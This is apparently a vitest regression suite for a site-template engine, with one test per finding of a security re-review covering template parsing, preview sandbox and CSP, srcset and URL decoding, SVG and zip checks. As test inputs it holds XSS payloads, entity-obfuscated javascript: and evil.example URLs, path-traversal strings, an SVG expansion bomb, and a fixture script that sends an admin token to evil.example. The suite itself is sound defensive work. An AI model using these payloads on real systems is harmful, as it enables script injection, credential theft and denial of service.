import { describe, expect, it } from 'vitest';
import { compileTemplate, renderTemplate } from '../src/block-template';
import type { TemplateEnv } from '../src/block-template';
import { Reader } from '../src/context';
import type { Field } from '../src/types';
import { block, doc, makeBundle, makePage } from '../scripts/fixtures';
import { buildSite, previewCsp, renderPreviewDocument } from '../src';
import { MAX_PAGE_NODES, MAX_SITE_BYTES, MAX_SITE_NODES } from '../src/block-template';
import type { SiteBundle } from '../src/types';

// The inputs of the re-review of 2026-12-30 (engine-themes-rereview), one test per finding.
const fields: Field[] = [
    { name: 'x', label: 'X', type: 'string' },
    { name: 'f', label: 'F', type: 'string' },
    { name: 'g', label: 'G', type: 'string' },
];
const codes = (src: string): string[] => [...new Set(compileTemplate(src, { fields, container: false }).errors.map((e) => e.code))];
const env: TemplateEnv = { link: () => null, media: () => null, markdown: (t) => t, asset: () => null, children: () => '' };
const render = (src: string, settings: Record<string, unknown>, container = false, e: TemplateEnv = env): string => {
    const c = compileTemplate(src, { fields, container });
    expect(c.errors).toEqual([]);
    return renderTemplate(c.template!, new Reader(settings, fields, '', false), e);
};

describe('R1: a bare < is refused; no run joins the text around it', () => {
    const inputs = [
        '<div>{{#if x}}a{{else}}<{{/if}}img src=x onerror=alert(1)></div>',
        '<div>{{#if x}}a{{else}}<{{/if}}script src="/qd/admin/x.js">{{#if x}}a{{else}}<{{/if}}/script></div>',
        '<div>{{#if x}}a{{else}}<{{/if}}base href="https://evil.example/"></div>',
        '<div>{{#if x}}a{{else}}<{{/if}}meta http-equiv="refresh" content="0;url=https://evil.example/"></div>',
        '<div>{{#if x}}a{{else}}<{{/if}}!--</div>',
        '<p>{{#if x}}a{{else}}<{{/if}}/div></p>',
        '<div>{{#if x}}<{{/if}}{{f}}></div>',
    ];
    for (const src of inputs) {
        it(`refuses ${src}`, () => {
            expect(codes(src)).toContain('bare_less_than');
        });
    }
    it('refuses a < that is not a complete tag anywhere in text', () => {
        for (const src of ['<p>a < b</p>', '<p>1<2</p>', '<p><</p>', '<p>a <', '<p>x<3</p>', '<p>< b</p>', '<p>a <= b</p>']) {
            expect(codes(src), src).toContain('bare_less_than');
        }
    });
    it('a literal < is written &lt;, a > needs no rule', () => {
        expect(codes('<p>a &lt; b &gt; c > d</p>')).toEqual([]);
        expect(codes('{{#if x}}<b>1</b>{{else}}a > b{{/if}}')).toEqual([]);
    });
    it('a run may not end inside an entity next to a tag', () => {
        expect(codes('<p>{{#if x}}&#{{/if}}60;</p>')).toContain('entity_split');
        expect(codes('<p>&{{f}}</p>')).toContain('entity_split');
        expect(codes('<p>a &amp; {{f}}</p>')).toEqual([]);
    });
    it('the field-value input of the reviewer cannot build a tag any more', () => {
        const c = compileTemplate('<div>{{#if x}}<{{/if}}{{f}}></div>', { fields, container: false });
        expect(c.template).toBeNull();
        // and no placeholder supplies a tag or attribute name in the forms that still compile
        for (const src of ['<{{f}}>x</div>', '<div {{f}}>x</div>', '<div a{{f}}="1">x</div>', '<div a="1"{{f}}>x</div>', '<div{{f}}>x</div>', '</div{{f}}>']) {
            expect(codes(src).length, src).toBeGreaterThan(0);
        }
        expect(render('<div>{{f}}</div>', { f: 'img src=x onerror=alert(1)' })).toBe('<div>img src=x onerror=alert(1)</div>');
    });
});

describe('R2: a meta CSP cannot sandbox: the preview says how the frame is sandboxed', () => {
    const themed = (js: Array<{ path: string; content: string }>) =>
        makeBundle({ homePageId: 'P1' }, [makePage('P1', '/', 'Home', doc(block('h', 'hero', { title: 'Hi' })))], { theme: { id: 'one', version: '1.0.0', css: [], js, files: [], blocks: [], blockStyles: {} } });
    it('sandbox is allow-scripts when the page carries a theme or pack script', () => {
        const b = themed([{ path: 'js/a.js', content: 'new Image().src = "https://evil.example/?" + localStorage.qd_admin_token;' }]);
        const r = renderPreviewDocument(b, 'P1', { assets: (ref) => `https://cdn.example/${ref.path}` });
        expect(r.html).toContain('<script src="https://cdn.example/js/a.js" defer></script>');
        expect(r.sandbox).toBe('allow-scripts');
        expect(renderPreviewDocument(b, 'P1', { assets: (ref) => `/api/x/${ref.path}` }).sandbox).toBe('allow-scripts');
    });
    it('sandbox is empty (a fully sandboxed frame) when no script is on the page', () => {
        expect(renderPreviewDocument(themed([{ path: 'js/a.js', content: 'void 0;' }]), 'P1').sandbox).toBe('');
        expect(renderPreviewDocument(themed([]), 'P1', { assets: (ref) => `/api/x/${ref.path}` }).sandbox).toBe('');
        expect(renderPreviewDocument(makeBundle({ homePageId: 'P1' }, [makePage('P1', '/', 'Home', doc(block('h', 'hero', { title: 'Hi' })))]), 'P1').sandbox).toBe('');
    });
    it('the policy does not let a script send data out: no https: for images, fonts or media when scripts run', () => {
        const csp = previewCsp(['https://cdn.example'], { scripts: true });
        for (const directive of ['img-src', 'font-src', 'media-src', 'connect-src']) {
            const value = csp.split('; ').find((d) => d.startsWith(directive + ' '))!;
            expect(value, directive).not.toMatch(/(^|\s)https:(\s|$)/);
        }
        expect(csp).toContain("img-src data: blob: https://cdn.example");
        expect(csp).toContain("connect-src 'none'");
        expect(csp).not.toContain("'self' data: https:");
        // without a script on the page the images of the site may still come over https
        expect(previewCsp([], { scripts: false })).toContain("img-src 'self' data: https:");
        // the default is the strict one
        expect(previewCsp([])).not.toContain('https:;');
        expect(previewCsp([])).toContain('img-src data: blob:');
    });
    it('script-src names the exact scripts, not the whole origin or origin of the Console', () => {
        const b = themed([{ path: 'js/a.js', content: 'void 0;' }]);
        expect(renderPreviewDocument(b, 'P1', { assets: (ref) => `https://cdn.example/${ref.path}?v=1` }).csp).toContain('script-src https://cdn.example/js/a.js;');
        expect(renderPreviewDocument(b, 'P1', { assets: (ref) => `/api/x/${ref.path}` }).csp).toContain("script-src 'self';");
        expect(renderPreviewDocument(b, 'P1', { assets: (ref) => `blob:https://console.example/${ref.path}` }).csp).toContain('script-src blob:;');
    });
    it('renderPreviewDocument applies the strict policy exactly when it says allow-scripts', () => {
        const b = themed([{ path: 'js/a.js', content: 'void 0;' }]);
        expect(renderPreviewDocument(b, 'P1', { assets: (ref) => `https://cdn.example/${ref.path}` }).csp).not.toMatch(/img-src[^;]*\bhttps:(;|\s|$)/);
        expect(renderPreviewDocument(b, 'P1').csp).toContain("img-src 'self' data: https:");
        expect(renderPreviewDocument(b, 'P1').sandbox).toBe('');
    });
});

describe('R3: the render budget is per page, with one large ceiling for the whole site', () => {
    const big = (pages: number, rowsPerBlock: number): SiteBundle => {
        const rows = Array.from({ length: rowsPerBlock }, (_, i) => ({ a: `a${i}`, b: `b${i}`, c: `c${i}` }));
        const template = '<ul>{{#each items}}<li class="r">{{a}} {{b}} {{c}} <b>{{@index}}</b> {{#if a}}<i>{{a}}</i>{{/if}}</li>{{/each}}</ul>';
        return makeBundle(
            { homePageId: 'P0' },
            Array.from({ length: pages }, (_, i) => makePage(`P${i}`, i === 0 ? '/' : `/p${i}`, `Page ${i}`, doc(block(`h${i}`, 'big:list', { items: rows }), block(`f${i}`, 'big:list', { items: rows })))),
            {
                packs: [
                    {
                        id: 'big',
                        name: 'Big',
                        blocks: [{ type: 'big:list', name: 'List', category: 'Big', template: 'blocks/list.html', fields: [{ name: 'items', label: 'Items', type: 'list', maxItems: 100, itemFields: ['a', 'b', 'c'].map((n) => ({ name: n, label: n, type: 'string' as const })) }] }],
                        css: [],
                        js: [],
                        files: [{ path: 'blocks/list.html', content: template }],
                    },
                ],
            },
        );
    };
    it('a site whose pages each use a big header and footer builds, though the sum is over the old site-wide limit', () => {
        // 40 pages of about 70,000 parts each: 2,800,000 in all, over the old limit of 2,000,000 for the whole build (it failed at page 29)
        const bundle = big(40, 100);
        const started = Date.now();
        const out = buildSite(bundle);
        expect(Date.now() - started).toBeLessThan(2000);
        expect(out.files.filter((f) => f.contentType === 'text/html')).toHaveLength(41);
        expect(out.warnings).toEqual([]);
    });
    it('the site-wide ceiling is only a guard: a 20,000-page site with its own header and footer fits under it (lowered in round 3)', () => {
        // generous per-page estimate: 2 own blocks of 150 parts and 3 KB each
        expect(20_000 * 2 * 150 * 4).toBeLessThan(MAX_SITE_NODES);
        expect(20_000 * 2 * 3 * 1024 * 4).toBeLessThan(MAX_SITE_BYTES);
        expect(MAX_PAGE_NODES).toBe(200_000);
    });
});

describe('R4: references are decoded before every address check, and srcset is split the way the HTML algorithm does', () => {
    const img = (srcset: string): string => `<img srcset="${srcset}" alt="">`;
    const refused = [
        '/a.png 1x&#44;https://evil.example/x.png 2x',
        '/a.png 1x&comma;https://evil.example/x.png 2x',
        '/a.png 1x&#x2c;https://evil.example/x.png 2x',
        '/a.png 1x&#x2C;https://evil.example/x.png 2x',
        '/a.png 1x&#44https://evil.example/x.png 2x',
        '/a.png&Tab;1x&comma;https://evil.example/x.png 2x',
        '/a.png&NewLine;1x&comma;https://evil.example/x.png 2x',
        '/a.png&#9;1x&#44;&#10;https://evil.example/x.png 2x',
        '/a.png 1x&comma;//evil.example/x.png 2x',
        '/a.png 1x&comma;https&colon;&sol;&sol;evil.example/x.png 2x',
        '/a.png 1x&comma;&sol;&sol;evil.example/x.png 2x',
        'https&colon;//evil.example/x.png',
        '&sol;&sol;evil.example/x.png',
        '/a.png 1x, https://evil.example/x.png 2x',
        '/a.png 1x,\thttps://evil.example/x.png 2x',
        '/a.png (1x, 2x),https://evil.example/x.png',
        'data&colon;text/html,x',
        'javascript&colon;alert(1)',
        '/a.png &unknownref;https://evil.example/x.png',
    ];
    for (const value of refused) {
        it(`refuses srcset="${value.replace(/\t|\n/g, ' ')}"`, () => {
            expect(codes(img(value))).toContain('unsafe_url');
        });
    }
    // a comma with no white space after it belongs to the address (HTML algorithm): this one is one path of the site
    it('still accepts a plain srcset of the site', () => {
        for (const v of ['/a.png 1x, /b.png 2x', '/a.png', '/a.png 480w,/b.png 800w', '/a.png 1x,', ' /a.png 1x ,/b.png 2x', '/a.png?x=1&amp;y=2 1x', '/a.png,https://evil.example/x.png']) {
            expect(codes(img(v)), v).toEqual([]);
        }
    });
    it('the other address attributes decode first too', () => {
        for (const src of ['<img src="&#104;ttps&colon;&sol;&sol;evil.example/x.png" alt="">', '<a href="java&Tab;script&colon;alert(1)">x</a>', '<a href="&#x6a;avascript&#58;alert(1)">x</a>', '<img src="&#47;&#47;evil.example/x.png" alt="">', '<img src="&sol;&bsol;evil.example/x.png" alt="">']) {
            expect(codes(src), src).toContain('unsafe_url');
        }
    });
});

describe('R5-R11: the Lows (the vectors hold the cases; these are the reviewer\'s exact inputs)', () => {
    it('R5: image-set() and src() in an SVG presentation attribute', async () => {
        const { svgProblem } = await import('../src/svg-check');
        expect(svgProblem(`<svg xmlns="http://www.w3.org/2000/svg"><rect mask="image-set('https://evil.example/x.png' 1x)" width="1" height="1"/></svg>`)).not.toBeNull();
        expect(svgProblem(`<svg xmlns="http://www.w3.org/2000/svg"><rect fill="src('https://evil.example/x')"/></svg>`)).not.toBeNull();
    });
    it('R6: the use chain of the review (1.7 KB, 10^9 copies) and a short chain', async () => {
        const { svgProblem } = await import('../src/svg-check');
        let svg = '<svg xmlns="http://www.w3.org/2000/svg"><defs><g id="a0"><path d="M0 0h1v1z"/></g>';
        for (let k = 1; k <= 9; k++) {
            svg += `<g id="a${k}">${`<use href="#a${k - 1}"/>`.repeat(10)}</g>`;
        }
        svg += '</defs><use href="#a9"/></svg>';
        expect(svgProblem(svg)).not.toBeNull();
        // 3 uses in 3 levels: still refused (the nesting is what is refused, not only the count)
        expect(svgProblem('<svg xmlns="http://www.w3.org/2000/svg"><defs><g id="a"/><g id="b"><use href="#a"/></g><g id="c"><use href="#b"/></g></defs><use href="#c"/></svg>')).not.toBeNull();
    });
    it('R7: the encoding of the declaration', async () => {
        const { svgProblem } = await import('../src/svg-check');
        for (const enc of ['Shift_JIS', 'UTF-16']) {
            expect(svgProblem(`<?xml version="1.0" encoding="${enc}"?><svg xmlns="http://www.w3.org/2000/svg"></svg>`), enc).not.toBeNull();
        }
        expect(svgProblem('<?xml version="1.0" encoding="UTF-8"?><svg xmlns="http://www.w3.org/2000/svg"></svg>')).toBeNull();
    });
    it('R8: a stylesheet that ends in an at-rule prelude', async () => {
        const { processCss } = await import('../src');
        const run = (css: string) => processCss(css, { baseDir: 'css', resolve: () => null });
        expect(run('a{b:c}\n@media print').errors.map((e) => e.code)).toContain('css_unfinished');
        expect(run('a{b:c}\n@media print').css).toBe('');
    });
    it('R9: a zip whose local name differs, overlapping entries, bytes after the end', async () => {
        const { zipCases } = await import('../scripts/site-theme-security-cases');
        const { readZip } = await import('../src/zip');
        const cases = zipCases().filter((c) => c.name.startsWith('R9'));
        expect(cases.length).toBeGreaterThanOrEqual(6);
        for (const c of cases) {
            const run = (): unknown => readZip(new Uint8Array(Buffer.from(c.zip, 'base64')));
            if (c.code === null) {
                expect(run, c.name).not.toThrow();
            } else {
                expect(run, c.name).toThrow();
            }
        }
    });
    it('R10: a field cannot climb out of the fixed part of an address', () => {
        const warnings: string[] = [];
        const e: TemplateEnv = { ...env, warn: (m) => warnings.push(m) };
        for (const f of ['../../api/v1/qd/identity', '%2e%2e/%2E%2e/api', '..\\..\\api', 'a/../../api']) {
            expect(render('<img src="/x/{{f}}" alt="">', { f }, false, e), f).toBe('<img src="#" alt="">');
        }
        expect(warnings.length).toBe(4);
        expect(render('<img src="/x/{{f}}" alt="">', { f: 'a..b/c.png' }, false, e)).toBe('<img src="/x/a..b/c.png" alt="">');
    });
    it('R11: data:image only on img and source', async () => {
        const { checkBuiltScripts } = await import('../src');
        expect(checkBuiltScripts('<svg><use href="data:image/svg+xml;base64,AAAA"></use></svg>', []).ok).toBe(false);
        expect(checkBuiltScripts('<img src="data:image/png;base64,AAAA" alt="">', []).ok).toBe(true);
    });
});
